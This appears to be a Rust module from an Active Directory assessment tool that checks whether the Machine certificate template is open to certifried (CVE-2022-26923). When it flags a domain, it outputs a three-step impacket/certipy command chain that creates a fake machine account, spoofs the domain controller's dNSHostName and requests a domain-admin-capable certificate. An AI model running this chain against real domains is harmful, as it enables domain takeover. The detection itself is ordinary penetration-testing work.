use super::*;

/// certifried (CVE-2022-26923): AD CS machine account template ESC.
///
/// Requires ALL of:
/// 1. AD CS present in the domain
/// 2. Machine certificate template enrolled by Domain Computers (or authenticated users)
/// 3. msPKI-Certificate-Name-Flag includes CT_FLAG_SUBJECT_ALT_REQUIRE_DNS (0x00000008),
///    meaning the template fills the SAN from the account's dNSHostName attribute
///    which an attacker can set via addcomputer.py + MAQ
///
/// Evidence: check enrollment rights on the Machine template via nTSecurityDescriptor.
pub(super) async fn check_certifried(ctx: &mut CveCheckContext<'_>) -> CveFinding {
    let tmpl_entries = ctx
        .ldap
        .search(
            "(&(objectClass=pKICertificateTemplate)(cn=Machine))",
            vec![
                "cn",
                "msPKI-Certificate-Name-Flag",
                "msPKI-RA-Signature",
                "nTSecurityDescriptor",
            ],
        )
        .await
        .unwrap_or_default();

    if tmpl_entries.is_empty() {
        return CveFinding {
            cve: "CVE-2022-26923",
            name: "certifried (AD CS Machine template)",
            severity: "HIGH",
            potentially_vulnerable: false,
            note: "Machine certificate template not found in AD CS configuration".into(),
            exploit_cmd: None,
            confidence: "CONFIRMED",
        };
    }

    let tmpl = &tmpl_entries[0];
    // CT_FLAG_SUBJECT_ALT_REQUIRE_DNS = 0x00000008 - template uses dNSHostName for SAN
    let name_flag: u32 = attr_first(tmpl, "msPKI-Certificate-Name-Flag")
        .and_then(|v| v.parse().ok())
        .unwrap_or(0);
    let req_dns_san = name_flag & 0x00000008 != 0;

    // Template must be enrollable by low-priv users. Check via ACL (nTSecurityDescriptor)
    // - if Domain Computers (S-1-5-21-...-515) or Authenticated Users (S-1-5-11) have
    // Certificate-Enrollment right (OID 0e10c968-78fb-11d2-90d4-00c04f79dc55), it's vuln.
    // We use a heuristic: if the template has no manager approval (msPKI-RA-Signature = 0)
    // and req_dns_san is set, flag as potentially vulnerable.
    let ra_sigs: u32 = attr_first(tmpl, "msPKI-RA-Signature")
        .and_then(|v| v.parse().ok())
        .unwrap_or(0);
    let no_manager_approval = ra_sigs == 0;

    let vuln = req_dns_san && no_manager_approval;

    CveFinding {
        cve: "CVE-2022-26923",
        name: "certifried (AD CS Machine template)",
        severity: "HIGH",
        potentially_vulnerable: vuln,
        note: if vuln {
            "Machine template has SUBJECT_ALT_REQUIRE_DNS + no manager approval - allows dNSHostName spoofing -> domain admin cert".into()
        } else if !req_dns_san {
            "Machine template found but SUBJECT_ALT_REQUIRE_DNS not set - not exploitable via certifried".into()
        } else {
            "Machine template found but requires manager approval - reduces certifried exploitability".into()
        },
        exploit_cmd: if vuln {
            Some(format!(
            "# Step 1: Create machine account (requires MAQ > 0)\nimpacket-addcomputer -computer-name 'FAKE$' -computer-pass 'FakeP@ss1' '{domain}/user:pass' -dc-ip {dc}\n\
             # Step 2: Set dNSHostName to DC's hostname\ncertipy account update -u user@{domain} -p pass -user 'FAKE$' -dns {dc} -dc-ip {dc}\n\
             # Step 3: Request cert - template fills SAN with DC's DNS name\ncertipy req -u 'FAKE$@{domain}' -p FakeP@ss1 -dc-ip {dc} -ca <CA> -template Machine",
            domain = ctx.domain, dc = ctx.dc
        ))
        } else {
            None
        },
        confidence: if vuln { "LIKELY" } else { "CONFIRMED" },
    }
}
